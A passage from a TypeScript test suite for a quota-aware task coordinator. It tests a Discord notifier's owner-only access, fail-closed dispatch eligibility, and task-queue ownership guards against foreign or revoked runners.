            send: async (payload: any) => {
              sentPayloads.push(payload);
            },
          }),
        },
      };

      const notifier = new DiscordNotifier(
        {
          discordNotificationChannelId: 'chan-1',
          discordOwnerUserId: '334455667788990011',
        },
        { client: mockClient }
      );
      await notifier.initialize();

      const sampleAlert: any = {
        pool: {
          poolId: 'claude',
          poolGroup: 'claude',
          displayName: 'Claude 5.5 Sonnet',
          remainingFraction: 0.2,
          resetTime: new Date(Date.now() + 3600_000).toISOString(),
          hoursUntilReset: 1,
          models: ['claude-sonnet-5-5-high'],
        },
        milestoneHours: 3,
        remainingPercentage: 20,
        triggeredAt: new Date().toISOString(),
      };

      await notifier.notifyQuotaAlert(sampleAlert);
      assert.equal(sentPayloads.length, 1);
      assert.equal(sentPayloads[0].content, '<@334455667788990011>');
      assert.ok(!sentPayloads[0].embeds[0].description.includes('<@334455667788990011>'));

      await notifier.updateConfig({ discordPingOwner: false });
      await notifier.notifyQuotaAlert(sampleAlert);
      assert.equal(sentPayloads.length, 2);
      assert.equal(sentPayloads[1].content, undefined);
      assert.ok(!sentPayloads[1].embeds[0].description.includes('<@334455667788990011>'));
    });

    it('strictly blocks non-owner Discord users on /quota, repo_select, and modal_dispatch when discordOwnerUserId is set', async () => {
      let dispatchCount = 0;
      const notifier = new DiscordNotifier(
        {
          discordOwnerUserId: 'owner-user-1',
          repositories: [
            { id: 'agylity', name: 'Agylity', path: '/repos/agylity', defaultBranch: 'main' },
          ],
        },
        {
          onQuotaRequested: async () => [],
          onDispatchRequested: async () => {
            dispatchCount++;
            return { success: true, branchName: 'antigravity/task-1', durationMs: 10 };
          },
        }
      );

      let quotaReply: any = null;
      await notifier.handleInteraction({
        user: { id: 'intruder-999', username: 'intruder' },
        commandName: 'quota',
        isChatInputCommand: () => true,
        reply: async (payload: any) => {
          quotaReply = payload;
        },
      });
      assert.equal(quotaReply?.ephemeral, true);
      assert.ok(quotaReply?.content.includes('[Blocked] Single-User Binding'));

      let selectReply: any = null;
      let modalShown = false;
      await notifier.handleInteraction({
        user: { id: 'intruder-999', username: 'intruder' },
        customId: 'repo_select',
        values: ['agylity'],
        isChatInputCommand: () => false,
        isStringSelectMenu: () => true,
        reply: async (payload: any) => {
          selectReply = payload;
        },
        showModal: async () => {
          modalShown = true;
        },
      });
      assert.equal(modalShown, false);
      assert.equal(selectReply?.ephemeral, true);
      assert.ok(selectReply?.content.includes('[Blocked] Single-User Binding'));

      let modalEdit: any = null;
      await notifier.handleInteraction({
        user: { id: 'intruder-999', username: 'intruder' },
        customId: 'modal_dispatch:agylity',
        fields: { getTextInputValue: () => 'Malicious prompt' },
        isChatInputCommand: () => false,
        isStringSelectMenu: () => false,
        isModalSubmit: () => true,
        deferReply: async () => {},
        editReply: async (payload: any) => {
          modalEdit = payload;
        },
      });
      assert.equal(dispatchCount, 0);
      assert.ok(modalEdit?.content.includes('[Blocked] Single-User Binding'));

      let ownerEdit: any = null;
      await notifier.handleInteraction({
        user: { id: 'owner-user-1', username: 'otter' },
        customId: 'modal_dispatch:agylity',
        fields: { getTextInputValue: (id: string) => (id === 'task_prompt' ? 'Valid prompt' : '') },
        isChatInputCommand: () => false,
        isStringSelectMenu: () => false,
        isModalSubmit: () => true,
        deferReply: async () => {},
        editReply: async (payload: any) => {
          ownerEdit = payload;
        },
      });
      assert.equal(dispatchCount, 1);
      assert.ok(ownerEdit?.content.includes('[Success]'));
    });

    it('enforces TOFU session pinning when discordOwnerUserId is unset and blocks secondary users', async () => {
      const notifier = new DiscordNotifier(
        {
          repositories: [
            { id: 'agylity', name: 'Agylity', path: '/repos/agylity', defaultBranch: 'main' },
          ],
        },
        {
          onQuotaRequested: async () => [],
        }
      );

      let firstReply: any = null;
      await notifier.handleInteraction({
        user: { id: 'first-user-1', username: 'otter' },
        commandName: 'quota',
        isChatInputCommand: () => true,
        reply: async (payload: any) => {
          firstReply = payload;
        },
      });
      assert.ok(firstReply?.embeds);
      assert.equal(notifier.getBoundOwnerUserId(), 'first-user-1');

      let secondReply: any = null;
      await notifier.handleInteraction({
        user: { id: 'second-user-2', username: 'other' },
        commandName: 'quota',
        isChatInputCommand: () => true,
        reply: async (payload: any) => {
          secondReply = payload;
        },
      });
      assert.equal(secondReply?.ephemeral, true);
      assert.ok(secondReply?.content.includes('[Blocked] Single-User Binding'));
    });

    it('Coordinator.dispatch rejects mismatched requestedByUserId when discordOwnerUserId is configured', async () => {
      const { dir, cleanup } = makeTempDir('coord_owner_');
      const store = new ConfigStore(path.join(dir, 'test.db'), {
        coordinatorEnabled: true,
        discordOwnerUserId: 'owner-123',
      });
      const coordinator = new Coordinator({ configStore: store });

      const blocked = await coordinator.dispatch({
        repositoryId: 'Agylity',
        prompt: 'Unauthorized task',
        requestedByUserId: 'intruder-456',
      });
      assert.equal(blocked.success, false);
      assert.ok(blocked.error?.includes('Single-User Binding'));

      store.close();
      cleanup();
    });
  });

  describe('7. CLI JSON Preamble Extraction & Dynamic Config Updates', () => {
    it('extractCliJsonPayload parses agy --output-format json models output with leading status line', async () => {
      const realAgyStdout = `Fetching available models...\n{\n  "conversation_id": null,\n  "status": "completed",\n  "command": {\n    "name": "models",\n    "data": {\n      "models": [\n        { "id": "gemini-4-argon-high", "label": "Gemini 4 Argon (High)" },\n        { "id": "claude-sonnet-5-5", "label": "Claude Sonnet 5.5" }\n      ]\n    }\n  }\n}\n`;

      const extracted = extractCliJsonPayload(realAgyStdout) as any;
      assert.equal(extracted.status, 'completed');
      assert.equal(extracted.command.data.models.length, 2);

      const client = new ConnectRpcQuotaClient({
        enableProcessDiscovery: false,
        enableCli: true,
        execFileFn: async () => ({ stdout: realAgyStdout, stderr: '' }),
      });

      // Models-only output carries no quota buckets, so CLI quota probing fails closed.
      await assert.rejects(() => client.probeViaCli(), /no quota pools/);
    });

    it('CompositeNotifier preserves NotifierOptions when dynamically activating channels via updateConfig', async () => {
      let quotaCallbackInvoked = false;
      const composite = await createNotifier('none', {
        onQuotaRequested: async () => {
          quotaCallbackInvoked = true;
          return [];
        },
      });

      await composite.initialize();
      await composite.updateConfig?.({
        notificationChannels: ['discord'],
        notificationChannel: 'discord',
      });

      const discordChild = (composite as any).getNotifier('discord') as DiscordNotifier | undefined;
      assert.ok(discordChild, 'DiscordNotifier should be dynamically instantiated');

      await discordChild.handleInteraction({
        user: { id: 'owner-1', username: 'otter' },
        commandName: 'quota',
        isChatInputCommand: () => true,
        reply: async () => {},
      });
      assert.equal(
        quotaCallbackInvoked,
        true,
        'Dynamically activated DiscordNotifier must retain onQuotaRequested callback'
      );

      await composite.shutdown();
    });

    it('QuotaEvaluator.updateConfig dynamically updates milestoneHours and alertThresholdPercent', () => {
      // Non-default values in non-sorted order: the assertion must fail if the constructor ignores the options or skips its descending sort.
      const evaluator = new QuotaEvaluator({
        milestoneHours: [6, 36, 18],
        alertThresholdPercent: 30,
      });
      assert.deepEqual(evaluator.milestoneHours, [36, 18, 6]);
      assert.equal(evaluator.alertThresholdPercent, 30);

      evaluator.updateConfig({
        milestoneHours: [6, 48, 1],
        alertThresholdPercent: 40,
      });
      assert.deepEqual(evaluator.milestoneHours, [48, 6, 1]);

      // An empty list would disable every milestone alert, so it is ignored.
      evaluator.updateConfig({ milestoneHours: [] });
      assert.deepEqual(evaluator.milestoneHours, [48, 6, 1]);
      assert.equal(evaluator.alertThresholdPercent, 40);
    });

    it('parseAgyTelemetry extracts NDJSON and JSON tokens, turns, and conversationId while gracefully falling back to plain text', async () => {
      const { parseAgyTelemetry } = await import('../../src/runner/index.js');

      assert.deepEqual(parseAgyTelemetry('Task completed cleanly'), {});
      assert.deepEqual(parseAgyTelemetry(''), {});
      assert.deepEqual(parseAgyTelemetry(undefined), {});

      const ndjson = [
        'Starting task run...',
        '{"type":"init","conversation_id":"conv-abc-123"}',
        'Working on branch...',
        '{"type":"turn","num_turns":4,"usage":{"input_tokens":1200,"output_tokens":350,"thinking_tokens":120,"total_tokens":1670}}',
        'Done!',
      ].join('\n');

      const parsed = parseAgyTelemetry(ndjson);
      assert.equal(parsed.conversationId, 'conv-abc-123');
      assert.equal(parsed.numTurns, 4);
      assert.equal(parsed.inputTokens, 1200);
      assert.equal(parsed.outputTokens, 350);
      assert.equal(parsed.thinkingTokens, 120);
      assert.equal(parsed.totalTokens, 1670);
    });

    it('RemoteSwarmRunner pre-claim auth guard pauses polling without claiming or failing tasks when unauthenticated', async () => {
      let execCalls = 0;
      const worker = new RemoteSwarmRunner({
        coordinatorUrl: 'http://127.0.0.1:8484',
        runnerId: 'guard-test-worker',
        execFileFn: async (file, args) => {
          execCalls++;
          if (file === 'agy' && args.includes('models')) {
            throw new Error('Error: Please sign in to view available models.');
          }
          return { stdout: '', stderr: '' };
        },
      });

      const isAuthed = await worker.checkAuthPreClaim();
      assert.equal(isAuthed, false);
      assert.equal(execCalls, 1);

      const isAuthedSecond = await worker.checkAuthPreClaim();
      assert.equal(isAuthedSecond, false);
      assert.equal(execCalls, 1, 'Should not re-spawn CLI command during cooldown');

      const task = await worker.pollOnce();
      assert.equal(task, null);
    });

    it('stops respawning the auth probe when it fails for a non-auth reason', async () => {
      let execCalls = 0;
      const worker = new RemoteSwarmRunner({
        coordinatorUrl: 'http://127.0.0.1:8484',
        runnerId: 'guard-test-worker',
        execFileFn: async () => {
          execCalls++;
          throw new Error('spawn agy ENOENT');
        },
      });

      for (let i = 0; i < 5; i++) {
        assert.equal(
          await worker.checkAuthPreClaim(),
          true,
          'a broken probe must not block polling'
        );
      }

      assert.equal(execCalls, 1, 'a failed probe is retried on a slow cadence, not every poll');
    });
  });

  describe('8. Dispatch Policy Resolution, Telemetry Failsafe & Repo Id Sanitise', () => {
    it('derives the per-pool policy from the resolved model, not raw substring matching', () => {
      const { dir, cleanup } = makeTempDir('coord_policy_');
      const store = new ConfigStore(path.join(dir, 'test.db'), {
        defaultDispatchModel: 'claude-sonnet-5-5',
      });
      const coordinator = new Coordinator({ configStore: store });

      // An omitted model must use the default model's pool (claude), whose built-in policy disables dispatch
      const omitted = coordinator.evaluateEligibility({});
      assert.equal(omitted.allowed, false);
      assert.equal(omitted.poolGroup, 'claude');
      assert.equal(omitted.code, 'OVERAGE_PROTECTION_TRIGGERED');

      for (const alias of ['sonnet', 'opus', 'gpt-oss', 'gpt-oss-120b']) {
        const check = coordinator.evaluateEligibility({ model: alias });
        assert.equal(check.allowed, false, `alias ${alias} should be blocked`);
        assert.equal(check.poolGroup, 'claude', `alias ${alias} should map to the claude pool`);
        assert.equal(check.code, 'OVERAGE_PROTECTION_TRIGGERED');
      }

      store.close();
      cleanup();
    });

    it("applies the omitted model's own pool policy, never another group's", () => {
      const { dir, cleanup } = makeTempDir('coord_policy_default_');
      const store = new ConfigStore(path.join(dir, 'test.db'), {
        defaultDispatchModel: 'gemini-4-hydrogen',
        poolGroupPolicies: {
          claude: { alertsEnabled: true, dispatchEnabled: false },
          gemini: { alertsEnabled: true, dispatchEnabled: true },
        },
      });
      const coordinator = new Coordinator({ configStore: store });
      coordinator.onQuotaUpdated([
        {
          poolId: 'gemini',
          poolGroup: 'gemini',
          displayName: 'Gemini Flash',
          remainingFraction: 0.8,
          resetTime: new Date(Date.now() + 3600000).toISOString(),
          hoursUntilReset: 1,
          models: ['gemini-4-hydrogen'],
        },
      ]);

      const omitted = coordinator.evaluateEligibility({});
      assert.equal(omitted.allowed, true);
      assert.equal(omitted.poolGroup, 'gemini');

      store.close();
      cleanup();
    });

    it('keeps ineligible cascade hops out of the stored failover chain', async () => {
      return withCoordinator(
        'coord_failover_elig_',
        { coordinatorEnabled: true },
        async ({ coordinator }) => {
          coordinator.onQuotaUpdated([
            {
              poolId: 'gemini',
              poolGroup: 'gemini',
              displayName: 'Gemini Flash',
              remainingFraction: 0.8,
              resetTime: new Date(Date.now() + 3 * 3600 * 1000).toISOString(),
              hoursUntilReset: 3,
              models: ['gemini-4-hydrogen'],
            },
          ]);

          // claude is dispatch-disabled by default, so it must not ride along as a failover hop.
          const refused = await coordinator.dispatch({
            repositoryId: 'agylity',
            prompt: 'Fail over across pools',
            cascade: [
              { model: 'gemini-4-hydrogen', effort: 'high' },
              { model: 'claude-sonnet-5-5', effort: 'high' },
            ],
          });
          assert.equal(refused.success, true);
          const refusedTask = coordinator.queue.getTask(refused.taskId!);
          assert.deepEqual(refusedTask?.cascade, [{ model: 'gemini-4-hydrogen', effort: 'high' }]);

          const eligible = await coordinator.dispatch({
            repositoryId: 'agylity',
            prompt: 'Fail over within the gemini pool',
            cascade: [
              { model: 'gemini-4-hydrogen', effort: 'high' },
              { model: 'gemini-4-argon', effort: 'medium' },
            ],
          });
          assert.equal(eligible.success, true);
          const eligibleTask = coordinator.queue.getTask(eligible.taskId!);
          assert.deepEqual(eligibleTask?.cascade, [
            { model: 'gemini-4-hydrogen', effort: 'high' },
            { model: 'gemini-4-argon', effort: 'medium' },
          ]);
        }
      );
    });

    it('fails closed with TELEMETRY_UNAVAILABLE when no quota pools are available', () => {
      const immediate = evaluateModelDispatchEligibility({
        requestedModel: 'gemini-4-argon',
        pools: [],
        scheduleMode: 'immediate',
      });
      assert.equal(immediate.allowed, false);
      assert.equal(immediate.code, 'TELEMETRY_UNAVAILABLE');
      assert.ok(immediate.reason?.includes('could not be read'));

      const overridden = evaluateModelDispatchEligibility({
        requestedModel: 'gemini-4-argon',
        pools: [],
        allowOverage: true,
      });
      assert.equal(overridden.allowed, true);

      const preReset = evaluateModelDispatchEligibility({
        requestedModel: 'gemini-4-argon',
        pools: [],
        scheduleMode: 'pre_reset',
      });
      assert.equal(preReset.allowed, false);
      assert.equal(preReset.code, 'QUOTA_BURN_CONDITIONS_NOT_MET');
    });

    it('fails closed when the pool group has no pool, or its fractions are unusable', () => {
      const pool = (over: Record<string, unknown>) => ({
        poolId: 'gemini',
        poolGroup: 'gemini',
        displayName: 'Gemini Argon',
        remainingFraction: 0.9,
        resetTime: new Date(Date.now() + 3600000).toISOString(),
        hoursUntilReset: 1,
        models: ['Gemini 4 Argon'],
        ...over,
      });

      const otherPoolGroup = evaluateModelDispatchEligibility({
        requestedModel: 'claude-sonnet-5-5',
        pools: [pool({})] as any,
      });
      assert.equal(otherPoolGroup.allowed, false);
      assert.equal(otherPoolGroup.code, 'TELEMETRY_UNAVAILABLE');

      // A pool whose fractions are unusable is unknown, not full headroom.
      const noFraction = evaluateModelDispatchEligibility({
        requestedModel: 'gemini-4-argon',
        pools: [pool({ remainingFraction: Number.NaN, weekly: undefined }) as any],
      });
      assert.equal(noFraction.allowed, false);
      assert.equal(noFraction.code, 'TELEMETRY_UNAVAILABLE');
    });

    it('honours allowOverage when the target pool has no usable telemetry', () => {
      const overridden = evaluateModelDispatchEligibility({
        requestedModel: 'gemini-4-argon',
        pools: [
          {
            poolId: 'claude',
            poolGroup: 'claude',
            displayName: 'Claude and GPT models',
            remainingFraction: 0.9,
            resetTime: new Date(Date.now() + 3600000).toISOString(),
            hoursUntilReset: 1,
          },
        ],
        allowOverage: true,
      });

      // Overage is the operator's override; an unknown pool must not lock dispatch when it is set.
      assert.equal(overridden.allowed, true);
      assert.equal(overridden.effectiveHeadroomPercent, 100);
      assert.equal(overridden.code, undefined);
    });

    it('does not let a fraction just below the floor round up over it', () => {
      const justUnder = evaluateModelDispatchEligibility({
        requestedModel: 'gemini-4-argon',
        minDispatchHeadroomPercent: 10,
        pools: [
          {
            poolId: 'gemini',
            poolGroup: 'gemini',
            displayName: 'Gemini Argon',
            remainingFraction: 0.095, // 9.5% must not round to 10 and clear a 10% floor
            resetTime: new Date(Date.now() + 3600000).toISOString(),
            hoursUntilReset: 1,
            models: ['Gemini 4 Argon'],
          } as any,
        ],
      });
      assert.equal(justUnder.allowed, false);
      assert.equal(justUnder.code, 'OVERAGE_PROTECTION_TRIGGERED');
    });

    it('ignores telemetry older than twice the probe interval', () => {
      return withTempDir('coord_stale_', (dir) => {
        const store = new ConfigStore(path.join(dir, 'test.db'), {
          quotaCheckIntervalSeconds: 60,
        });
        const sentryState = new SentryStateManager({ db: store.getDatabase() });

        try {
          sentryState.setState({
            version: 1,
            lastProbeAt: new Date(Date.now() - 3 * 3600 * 1000).toISOString(),
            lastProbeSource: 'connect_rpc',
            pools: {
              gemini: {
                resetTime: new Date(Date.now() + 3600000).toISOString(),
                remainingFraction: 0.8,
                firedMilestones: [],
                lastAlertSentAt: null,
              },
            },
          });

          const coordinator = new Coordinator({ configStore: store, sentryState });

          // A stale 80% is most wrong right after a reset, so it must not authorise dispatch.
          assert.equal(coordinator.getActivePools().length, 0);
        } finally {
          store.close();
        }
      });
    });

    it('rejects fresh persisted snapshots whose probe was unreachable, auth-gated or auth-required', () => {
      return withTempDir('coord_probe_health_', (dir) => {
        const store = new ConfigStore(path.join(dir, 'test.db'), {
          quotaCheckIntervalSeconds: 60,
        });
        const sentryState = new SentryStateManager({ db: store.getDatabase() });
        type AlertState = Parameters<SentryStateManager['setState']>[0];

        try {
          const coordinator = new Coordinator({ configStore: store, sentryState });
          const base: AlertState = {
            version: 1,
            lastProbeAt: new Date().toISOString(),
            lastProbeSource: 'connect_rpc',
            pools: {
              gemini: {
                resetTime: new Date(Date.now() + 3600000).toISOString(),
                remainingFraction: 0.8,
                firedMilestones: [],
                lastAlertSentAt: null,
              },
            },
          };

          const rejected: AlertState[] = [
            { ...base, lastProbeSource: 'unreachable' },
            { ...base, lastProbeSource: 'auth_required' },
            { ...base, lastProbeSource: 'connect_rpc', authRequired: true },
          ];
          for (const state of rejected) {
            sentryState.setState(state);
            assert.equal(
              coordinator.getActivePools().length,
              0,
              `${state.lastProbeSource} cannot authorise dispatch`
            );
          }

          for (const source of ['connect_rpc', 'cli'] as const) {
            sentryState.setState({ ...base, lastProbeSource: source });
            assert.ok(
              coordinator.getActivePools().length > 0,
              `${source} must authorise dispatch when fresh`
            );
          }
        } finally {
          store.close();
        }
      });
    });

    it('sanitises a repository name containing a colon or at-sign into the derived repository id', async () => {
      const { dir, cleanup } = makeTempDir('coord_repo_id_');
      const store = new ConfigStore(path.join(dir, 'test.db'), { coordinatorEnabled: true });
      const coordinator = new Coordinator({ configStore: store });
      coordinator.onQuotaUpdated([
        {
          poolId: 'gemini',
          poolGroup: 'gemini',
          displayName: 'Gemini Flash',
          remainingFraction: 0.8,
          resetTime: new Date(Date.now() + 3600000).toISOString(),
          hoursUntilReset: 1,
          models: ['gemini-4-hydrogen'],
        },
      ]);

      const res = await coordinator.dispatch({
        repositoryId: 'my:repo@v1',
        prompt: 'Sanitise the derived repository id',
      });
      assert.equal(res.success, true);
      const task = res.taskId ? coordinator.queue.getTask(res.taskId) : null;
      assert.equal(task?.repositoryId, 'my-repo-v1');

      store.close();
      cleanup();
    });
  });

  describe('9. Task Queue Ownership Guards, Lease Reaping & Schema Migration', () => {
    it('will not let a poll payload widen a registered worker scope', () => {
      return withQueue('orch_scope_', ({ queue }) => {
        queue.runners.registerRunnerHeartbeat({
          runnerId: 'runner-scoped',
          name: 'scoped',
          labels: ['docker'],
          repositories: [],
          status: 'idle',
        });

        const task = queue.enqueue({
          repositoryName: 'agylity',
          prompt: 'Needs linux',
          cascade: [{ model: 'gemini-4-argon', effort: 'high' }],
          requiredLabels: ['linux'],
        });

        const claimed = queue.claimNext({ runnerId: 'runner-scoped', labels: ['linux'] });
        assert.equal(claimed, null);
        assert.equal(queue.getTask(task.id)?.status, 'queued');
        assert.deepEqual(queue.runners.getRunner('runner-scoped')?.labels, ['docker']);
      });
    });

    it('reads an empty registered label or repository list as no restriction', () => {
      return withQueue('orch_scope_empty_', ({ queue }) => {
        queue.runners.registerRunnerHeartbeat({
          runnerId: 'runner-open',
          name: 'open',
          labels: [],
          repositories: [],
          status: 'idle',
        });

        const task = queue.enqueue({
          repositoryName: 'agylity',
          prompt: 'Open registration claims on poll scope',
          cascade: [{ model: 'gemini-4-argon', effort: 'high' }],
          requiredLabels: ['linux'],
        });

        // An empty registered array must not veto the poll payload that declares the real scope.
        const claimed = queue.claimNext({
          runnerId: 'runner-open',
          labels: ['linux'],
          repositories: ['agylity'],
        });
        assert.equal(claimed?.id, task.id);
      });
    });

    it('allocates backlog and routine numbers inside the insert transaction', () => {
      return withQueue('orch_number_tx_', ({ db, queue }) => {
        const raw = db.getRawDb() as any;
        const order: string[] = [];
        const originalExec = raw.exec.bind(raw);
        const originalPrepare = raw.prepare.bind(raw);
        raw.exec = (sql: string) => {
          if (/BEGIN IMMEDIATE/i.test(sql)) order.push('begin');
          else if (/^\s*COMMIT/i.test(sql)) order.push('commit');
          return originalExec(sql);
        };
        raw.prepare = (sql: string) => {
          if (/MAX\(task_number\).*backlog_tasks/i.test(sql)) order.push('backlog-max');
          else if (/MAX\(task_number\).*routine_tasks/i.test(sql)) order.push('routine-max');
          return originalPrepare(sql);
        };

        const backlog = queue.createBacklogTask({
          title: 'Backlog',
          prompt: 'number must be unique',
          repositoryId: 'agylity',
        });
        const routine = queue.createRoutineTask({
          title: 'Routine',
          prompt: 'number must be unique',
          repositoryId: 'agylity',
        });

        assert.equal(backlog.taskNumber, 1);
        assert.equal(routine.taskNumber, 1);
        // A max read outside the write transaction is the race that collides on the unique index.
        assert.deepEqual(order, [
          'begin',
          'backlog-max',
          'commit',
          'begin',
          'routine-max',
          'commit',
        ]);
      });
    });

    it('never surfaces a legacy null runner_id as the string "undefined"', () => {
      return withQueue('orch_runner_legacy_', ({ db, queue }) => {
        db.getRawDb()
          .prepare(
            `INSERT INTO swarm_runners
               (runner_id, name, labels_json, repositories_json, system_info_json)
             VALUES (NULL, 'legacy-runner', '["docker"]', '[]', '{}')`
          )
          .run();

        const runner = queue.runners.listRunners()[0];
        assert.equal(runner?.name, 'legacy-runner');
        assert.equal(runner?.runnerId, '');
        assert.notEqual(runner?.runnerId, 'undefined');
        assert.notEqual(runner?.runnerId, 'null');
      });
    });

    it('clamps an oversized runner agy update interval instead of firing immediately', async () => {
      let updates = 0;
      const runner = new RemoteSwarmRunner({
        coordinatorUrl: 'http://127.0.0.1:9',
        repositories: [],
        agyUpdateIntervalHours: 10_000,
        agyUpdater: {
          getVersion: async () => null,
          getCachedVersion: () => null,
          invalidate: () => {},
          update: async () => {
            updates++;
            return { before: null, after: null, updated: false };
          },
        },
      });

      try {
        (runner as any).scheduleAgyUpdateTimer();
        await new Promise((resolve) => setTimeout(resolve, 25));
        assert.equal(updates, 0);
      } finally {
        runner.stop();
      }
    });

    it('refuses a revoked worker heartbeat so it cannot re-claim a requeued task', () => {
      return withQueue('orch_owner_', ({ queue }) => {
        const task = queue.enqueue({
          repositoryName: 'agylity',
          prompt: 'Ownership guard',
          cascade: [{ model: 'gemini-4-argon', effort: 'high' }],
        });

        const claimed = queue.claimNext({ runnerId: 'runner-1' });
        assert.equal(claimed?.id, task.id);
        assert.equal(claimed?.status, 'claimed');

        assert.equal(queue.runners.revokeRunner('runner-1'), true);
        assert.equal(queue.getTask(task.id)?.status, 'queued');
        assert.equal(queue.getTask(task.id)?.runnerId, undefined);

        const result = queue.updateTaskStatus(task.id, {
          status: 'executing',
          runnerId: 'runner-1',
        });
        assert.equal(result?.applied, false);
        assert.equal(queue.getTask(task.id)?.status, 'queued');
        assert.equal(queue.getTask(task.id)?.runnerId, undefined);
      });
    });

    it('treats no_changes as a terminal success: recorded, stamped, then closed to further patches', () => {
      return withQueue('orch_nochanges_', ({ queue }) => {
        const task = queue.enqueue({
          repositoryName: 'agylity',
          prompt: 'Review the current discord bot modals',
          cascade: [{ model: 'claude-sonnet-5-5', effort: 'high' }],
        });
        queue.claimNext({ runnerId: 'runner-1' });

        const result = queue.updateTaskStatus(task.id, {
          status: 'no_changes',
          runnerId: 'runner-1',
          branchName: 'antigravity/task-abc-review-the-modals',
        });
        assert.equal(result?.applied, true);

        const stored = queue.getTask(task.id);
        assert.equal(stored?.status, 'no_changes');
        assert.ok(stored?.completedAt, 'a terminal status must stamp completedAt');
        assert.notEqual(stored?.branchName, 'main');

        const later = queue.updateTaskStatus(task.id, {
          status: 'completed',
          runnerId: 'runner-1',
        });
        assert.equal(later?.applied, false);
        assert.equal(queue.getTask(task.id)?.status, 'no_changes');
      });
    });

    it('persists issueUrls on a completed run, forwards them to the notifier, and closes the task to further patches', async () => {
      return withTempDir('orch_issues_', async (dir) => {
        const db = new AppDatabase(path.join(dir, 'test.db'));

        try {
          const updates: DispatchStatusUpdate[] = [];
          const coordinator = new Coordinator({
            configStore: new ConfigStore(db),
            notifier: {
              channelName: 'test',
              initialize: async () => {},
              notifyQuotaAlert: async () => ({ delivered: true, results: {} }),
              notifyDispatchStatus: async (update) => {
                updates.push(update);
              },
              notifyInfo: async () => {},
              shutdown: async () => {},
            },
          });

          const queue = coordinator.queue;
          const task = queue.enqueue({
            repositoryName: 'agylity',
            prompt: 'Review the discord bot modals and file the follow-up issues',
            cascade: [{ model: 'gemini-4-argon', effort: 'high' }],
          });
          queue.claimNext({ runnerId: 'runner-1' });

          const issueUrls = [
            'https://github.com/o/r/issues/14',
            'https://github.com/o/r/issues/15',
          ];
          const result = await coordinator.reportTaskStatus(task.id, {
            status: 'completed',
            runnerId: 'runner-1',
            issueUrls,
          });
          assert.equal(result?.applied, true);

          const stored = queue.getTask(task.id);
          assert.equal(stored?.status, 'completed');
          assert.deepEqual(stored?.issueUrls, issueUrls);
          // Issues are the deliverable of their own: no branch PR accompanies them.
          assert.equal(stored?.prUrl, undefined);

          const completedUpdate = updates.find((update) => update.status === 'completed');
          assert.ok(completedUpdate, 'the completion notice must reach the notifier');
          assert.deepEqual(completedUpdate.issueUrls, issueUrls);

          const later = queue.updateTaskStatus(task.id, {
            status: 'completed',
            runnerId: 'runner-1',
          });
          assert.equal(later?.applied, false);
          const reread = queue.getTask(task.id);
          assert.equal(reread?.status, 'completed');
          assert.deepEqual(reread?.issueUrls, issueUrls);
          assert.equal(reread?.prUrl, undefined);
        } finally {
          db.close();
        }
      });
    });

    it('keeps stored issueUrls when a later non-terminal patch omits the field', () => {
      return withQueue('orch_issues_retain_', ({ queue }) => {
        const task = queue.enqueue({
          repositoryName: 'agylity',
          prompt: 'File the follow-up issues while the run continues',
          cascade: [{ model: 'gemini-4-argon', effort: 'high' }],
        });
        queue.claimNext({ runnerId: 'runner-1' });

        const issueUrls = ['https://github.com/o/r/issues/14'];
        const first = queue.updateTaskStatus(task.id, {
          status: 'executing',
          runnerId: 'runner-1',
          issueUrls,
        });
        assert.equal(first?.applied, true);
        assert.deepEqual(queue.getTask(task.id)?.issueUrls, issueUrls);

        // A later report that says nothing about issues must not clear the ones already filed.
        const second = queue.updateTaskStatus(task.id, {
          status: 'executing',
          runnerId: 'runner-1',
          branchName: 'agy/task-abc-file-follow-ups',
        });
        assert.equal(second?.applied, true);
        const stored = queue.getTask(task.id);
        assert.equal(stored?.status, 'executing');
        assert.deepEqual(stored?.issueUrls, issueUrls);
      });
    });

    it('survives an unparsable claimed_at instead of failing the duration_ms NOT NULL constraint', () => {
      return withQueue('orch_bad_claim_', ({ db, queue }) => {
        const task = queue.enqueue({
          repositoryName: 'agylity',
          prompt: 'Corrupt claim stamp',
          cascade: [{ model: 'gemini-4-argon', effort: 'high' }],
        });
        queue.claimNext({ runnerId: 'runner-1' });

        // An unparsable stamp makes the elapsed derivation NaN; feeding that to duration_ms used to abort the UPDATE with a NOT NULL constraint violation.
        db.getRawDb()
          .prepare("UPDATE swarm_tasks SET claimed_at = 'not-a-timestamp' WHERE id = ?")
          .run(task.id);

        const patched = queue.updateTaskStatus(task.id, { status: 'completed' });
        assert.equal(patched?.applied, true);

        const stored = queue.getTask(task.id);
        assert.ok(stored);
        assert.equal(stored.status, 'completed');
        assert.ok(
          Number.isFinite(stored.durationMs),
          `expected a finite durationMs, got ${stored.durationMs}`
        );
        assert.ok(stored.durationMs >= 0);

        // Positive control: the fallback must not disarm the normal claimed_at -> now derivation.
        const timed = queue.enqueue({
          repositoryName: 'agylity',
          prompt: 'Valid claim stamp',
          cascade: [{ model: 'gemini-4-argon', effort: 'high' }],
        });
        queue.claimNext({ runnerId: 'runner-2' });
        db.getRawDb()
          .prepare('UPDATE swarm_tasks SET claimed_at = ? WHERE id = ?')
          .run(new Date(Date.now() - 30_000).toISOString(), timed.id);

        const completed = queue.updateTaskStatus(timed.id, { status: 'completed' });
        assert.equal(completed?.applied, true);

        const timedStored = queue.getTask(timed.id);
        assert.ok(timedStored);
        assert.equal(timedStored.status, 'completed');
        assert.ok(
          Number.isFinite(timedStored.durationMs) && timedStored.durationMs > 0,
          `expected a positive derived durationMs, got ${timedStored.durationMs}`
        );
      });
    });

    it('rejects cross-worker and queued-to-active status patches from a foreign runner', () => {
      return withQueue('orch_foreign_', ({ queue }) => {
        const task = queue.enqueue({
          repositoryName: 'agylity',
          prompt: 'Foreign runner guard',
          cascade: [{ model: 'gemini-4-argon', effort: 'high' }],
        });
        const claimed = queue.claimNext({ runnerId: 'runner-owner' });
        assert.equal(claimed?.status, 'claimed');

        const foreign = queue.updateTaskStatus(task.id, {
          status: 'executing',
          runnerId: 'runner-intruder',
        });
        assert.equal(foreign?.applied, false);
        assert.equal(queue.getTask(task.id)?.status, 'claimed');
        assert.equal(queue.getTask(task.id)?.runnerId, 'runner-owner');

        const queued = queue.enqueue({
          repositoryName: 'agylity',
          prompt: 'Queued takeover guard',
          cascade: [{ model: 'gemini-4-argon', effort: 'high' }],
        });
        const takeover = queue.updateTaskStatus(queued.id, {
          status: 'executing',
          runnerId: 'runner-intruder',
        });
        assert.equal(takeover?.applied, false);
        assert.equal(queue.getTask(queued.id)?.status, 'queued');
        assert.equal(queue.getTask(queued.id)?.runnerId, undefined);

        const owned = queue.updateTaskStatus(task.id, {
          status: 'executing',
          runnerId: 'runner-owner',
        });
        assert.equal(owned?.applied, true);
